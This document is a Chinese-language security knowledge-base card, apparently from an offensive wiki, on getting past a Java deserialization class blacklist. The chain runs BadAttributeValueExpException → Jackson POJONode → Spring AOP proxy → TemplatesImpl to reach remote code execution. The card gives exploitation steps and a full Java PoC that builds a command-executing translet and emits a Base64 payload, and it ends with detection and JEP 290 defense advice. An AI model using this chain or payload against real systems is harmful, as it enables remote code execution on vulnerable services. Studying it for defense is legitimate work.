---
id: web-java-deser-blacklist-map-functors-bava-pojonode-aop
title: 反序列化黑名单封禁 Map 入口与 commons-collections functors 后：BAVA 入口接 POJONode 包裹 Spring AOP 代理打 TemplatesImpl
type: scenario
domain: web
path: web/java/deserialization
technique: deser-blacklist-map-functors-bava-pojonode-aop-templatesimpl
tags:
- java
- deserialization
- blacklist-bypass
- jackson
- pojonode
- badattributevalueexp
- spring-aop
- templatesimpl
- commons-collections
- gadget-selection
- rce
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1108
  verified_at: '2026-12-13T02:42:04+08:00'
  notes: 已对照原文与全部30图核对；修正利用步骤2中原文PoC没有的占位类表述；dedup复核与HSTS卡为不同黑名单场景判定并列保留
url: /docs/web/java/deserialization/web-java-deser-blacklist-map-functors-bava-pojonode-aop/
draft: false
kb_aliases:
- BAVA POJONode 代理替代链
- HashMap Hashtable CC functors 黑名单绕过
- Jackson 链 TWrap（动态代理处理 TemplatesImpl）稳定化
- 黑名单禁用 commons-collections functors 后换链
- resolveClass 黑名单替代入口
---

## 一句话结论

当反序列化入口的 `resolveClass` 黑名单同时封禁 Map 类入口（`ConcurrentSkipListMap`/`HashMap`/`Hashtable`）与 `org.apache.commons.collections.functors.*`（CC1-CC7 执行段全部依赖的 Transformer 包）后，在 JDK8 环境可改用未被封禁的 `BadAttributeValueExpException`（BAVA）作入口，其 `val` 指向 Jackson `POJONode`，内部包裹一个实现 `javax.xml.transform.Templates` 接口的 Spring AOP 动态代理（target 为填好 `_bytecodes` 的 `TemplatesImpl`）：反序列化时 `BAVA.readObject → val.toString() → POJONode.toString() → Jackson Bean 序列化 → proxy.getOutputProperties() → JdkDynamicAopProxy 转发 → TemplatesImpl.newTransformer → defineClass` 执行字节码。

## 原理

- **CC 链被整包封禁即全部失效**：CC1/CC3/CC5/CC6/CC7/CC2/CC4 的执行段都离不开 `org.apache.commons.collections.functors` 中的 `ChainedTransformer`/`InvokerTransformer`/`TransformingComparator`/`InstantiateTransformer`。黑名单按该包前缀拦截后，即使入口类（`AnnotationInvocationHandler`/`TiedMapEntry`/`HashSet`/`Hashtable`）未被禁，也组不出完整链。
- **Map 入口被封**：`HashMap`（CC6）、`Hashtable`（CC7）、`ConcurrentSkipListMap` 被 `isAssignableFrom` 检查拦截，常见的“容器 readObject 触发 hashCode/equals”入口不可用，必须换非 Map 的可序列化入口。
- **BAVA 是未封禁的 toString 入口**：`BadAttributeValueExpException` 属 `java.management`，不在黑名单；JDK8（及更早）的 `readObject` 会对 `val` 字段调用 `toString()`。JDK15 起该字段被限定为 `String`，非 String 值只会被转成 `identityHashCode@ClassName` 字符串，此入口只适用于低版本 JDK。
- **POJONode 是 toString→getter 的桥**：`POJONode` 未重写 `toString`，`BaseJsonNode.toString → InternalNodeMapper.nodeToString → ObjectMapper.writeValueAsString`，等价于用 Jackson 序列化其内部对象；Jackson 按 Bean 规范枚举该对象的 getter 并反射调用。
- **为什么包裹 Spring AOP 代理而不是 TemplatesImpl 本体**：直接让 `POJONode` 包裹 `TemplatesImpl` 时，Jackson 会枚举 `TemplatesImpl` 的全部 getter，顺序和行为不稳定，且 `TemplatesImpl` 类名直接出现在序列化流中。改为包裹 JDK 动态代理：代理只实现 `Templates` 接口（含 `getOutputProperties()`/`newTransformer()`），Jackson 只会调用接口上的 getter；代理的 InvocationHandler 是 Spring `JdkDynamicAopProxy`，`AdvisedSupport.target` 设为 `TemplatesImpl`，`invoke` 时通过 `AopUtils.invokeJoinpointUsingReflection` 反射调用 target 的同名方法——getter 名与执行点同名，这就是该写法（动态代理处理 TemplatesImpl）提升链稳定性的原因，同时流中只出现代理类名。
- **执行段**：`TemplatesImpl.getOutputProperties → newTransformer → getTransletInstance → defineTransletClasses → TransletClassLoader.defineClass` 加载 `_bytecodes` 中的类，实例化时静态代码块/构造器执行命令（JDK16 之前默认可访问该内部类）。
- **生成端 writeReplace**：`BaseJsonNode.writeReplace` 会把 POJONode 替换为其它序列化形式，必须在生成端用 Javassist 删除/改写该方法，POJONode 才能原样进入序列化流。
- **黑名单失效的根因**：按少数类名/包名枚举已知链，未覆盖 BAVA、Jackson POJONode、Spring AOP 代理的组合；封禁 CC functors 只等于封禁 CC 家族，不等于封禁执行点（TemplatesImpl 仍可由别的 toString→getter 桥抵达）。

## 触发条件

- 存在可控的 Java 原生反序列化入口，且 `resolveClass` 采用类名/包前缀黑名单（本场景禁 `ConcurrentSkipListMap`、`HashMap`、`Hashtable` 与 `org.apache.commons.collections.functors.*`），未配置 JEP 290 白名单。
- JDK8 环境：BAVA 入口可用、`TemplatesImpl` 可直接访问（JDK16 起该内部类被强封装）。
- classpath 含 jackson-databind（`POJONode`）、spring-aop（`AdvisedSupport`/`JdkDynamicAopProxy`）；无需 commons-beanutils；commons-collections 存在但其 functors 已被禁用。
- 攻击者生成端能删除 `com.fasterxml.jackson.databind.node.BaseJsonNode.writeReplace`（改包重编译、Javassist 或等价字节码处理）。

## 利用步骤

1. 分析入口 `resolveClass` 黑名单范围，确认 Map 类与 commons-collections functors 包已被封禁，且 BAVA、Jackson、Spring AOP 未被覆盖。
2. 用 Javassist 生成继承 `AbstractTranslet` 的恶意类（静态代码块执行命令），其字节码放入 `byte[][]`；反射构造 `TemplatesImpl`，设置 `_name`、`_bytecodes`、`_tfactory`。
3. 构造 Spring AOP 代理：`AdvisedSupport.setTarget(templates)`；反射 `new JdkDynamicAopProxy(advisedSupport)` 作为 InvocationHandler；`Proxy.newProxyInstance(..., new Class[]{Templates.class}, handler)`。
4. `POJONode node = new POJONode(proxy)`；`BadAttributeValueExpException bave = new BadAttributeValueExpException(null)`，反射把 `val` 字段设为 node。
5. 生成端用 Javassist 删除 `BaseJsonNode.writeReplace`，序列化 `bave` 并 Base64 编码。
6. 将 Payload 送入 base64 反序列化入口，触发命令执行；调用栈中可见 `BeanPropertyWriter.serializeAsField → TemplatesImpl.getOutputProperties → newTransformer`。

## PoC

```java
// 1) 恶意 translet 字节码（继承 AbstractTranslet，静态块执行命令）
CtClass tpl = pool.makeClass("MyTemplate");
tpl.setSuperclass(pool.get("com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet"));
tpl.makeClassInitializer().insertBefore("Runtime.getRuntime().exec(\"calc\");");
byte[][] codes = { tpl.toBytecode() };

// 2) TemplatesImpl（JDK8 直接反射写私有字段即可）
TemplatesImpl templates = new TemplatesImpl();
setField(templates, "_name", "x");
setField(templates, "_tfactory", new TransformerFactoryImpl());
setField(templates, "_bytecodes", codes);

// 3) Spring AOP 代理 Templates 接口，target 指向 TemplatesImpl
AdvisedSupport as = new AdvisedSupport();
as.setTarget(templates);
Constructor<?> c = Class.forName("org.springframework.aop.framework.JdkDynamicAopProxy")
        .getConstructor(AdvisedSupport.class);
c.setAccessible(true);
Object proxy = Proxy.newProxyInstance(ClassLoader.getSystemClassLoader(),
        new Class[]{ Templates.class }, (InvocationHandler) c.newInstance(as));

// 4) POJONode 包代理，塞进 BAVA.val
POJONode node = new POJONode(proxy);
BadAttributeValueExpException bave = new BadAttributeValueExpException(null);
setField(bave, "val", node);

// 5) 生成端删除 BaseJsonNode.writeReplace 后序列化
CtClass base = ClassPool.getDefault().get("com.fasterxml.jackson.databind.node.BaseJsonNode");
base.removeMethod(base.getDeclaredMethod("writeReplace"));
base.toClass();
System.out.println(Base64.getEncoder().encodeToString(serialize(bave)));
```

```text
BadAttributeValueExpException.readObject
  -> val.toString()
    -> POJONode.toString -> BaseJsonNode.toString -> ObjectMapper.writeValueAsString
      -> BeanPropertyWriter.serializeAsField
        -> proxy.getOutputProperties -> JdkDynamicAopProxy.invoke
          -> TemplatesImpl.getOutputProperties -> newTransformer -> getTransletInstance
            -> defineTransletClasses -> defineClass -> 静态块执行
```

## 变体与关联

- 若黑名单只封 Map 而未封 functors：CC5（BAVA→TiedMapEntry→LazyMap）等不依赖 Map 入口的 CC 链仍可直接用，无需换库。
- 若只封 functors 未封 Map：Map 入口可继续用，但执行段必须换成非 functors 的 sink（如 Jackson/Spring 家族）。
- 与 [[web-java-deserialization-interface-proxy-templatesimpl-blacklist-bypass]] 的关系：该卡解决的是“类名黑名单/模块封装识别 TemplatesImpl”的问题（代理隐藏真实类名，Jackson 路由用 EventListenerList、Fastjson 路由用 JSONArray+BAVA）；本卡解决的是“入口类与 CC functors 被整包封禁后的选链”问题，入口为 BAVA、桥为 POJONode，触发条件与 PoC 均不同。
- 与 [[web-java-deser-jackson-pojonode-bava-writereplace-templatesimpl]] 的关系：同一 BAVA→POJONode 入口，但该卡包裹 TemplatesImpl 本体且不涉及黑名单；本卡用 Spring AOP 代理替换本体，提升稳定性并规避类名暴露。
- 与 [[web-java-deserialization-jackson-pojonode-spring-aop-templatesimpl-jdk17]] 的关系：JDK17 版本入口为 EventListenerList；本卡为 JDK8 下 BAVA 入口。
- 更高 JDK：JDK15+ BAVA 入口失效，可换 EventListenerList/UndoManager 等 toString 源；JDK16+ `TemplatesImpl` 被强封装且访问受限。
- 目标若启用 JEP 290 `ObjectInputFilter` 严格白名单，此链及绝大多数 CC 链均失效。

## 检测与防御

- 不要依赖类名黑名单：用 JEP 290 `ObjectInputFilter` 精确白名单，至少拒绝 `BadAttributeValueExpException`、`POJONode`、`java.lang.reflect.Proxy`/`com.sun.proxy.*`、`JdkDynamicAopProxy`/`AdvisedSupport`、`TemplatesImpl`。
- 流量侧检测 `rO0AB`/`AC ED 00 05` 原生序列化特征；关注流中同时出现 BAVA、POJONode、代理类与 Xalan 类名的组合。
- RASP 监控 `TransletClassLoader.defineClass`/`defineTransletClasses` 调用、Jackson 序列化动态代理并调用 `getOutputProperties` 的行为。
- 升级 JDK（15+ 使 BAVA 入口失效、16+ 强封装 TemplatesImpl）只能抬高门槛；根治是禁止对不可信数据做 Java 原生反序列化。
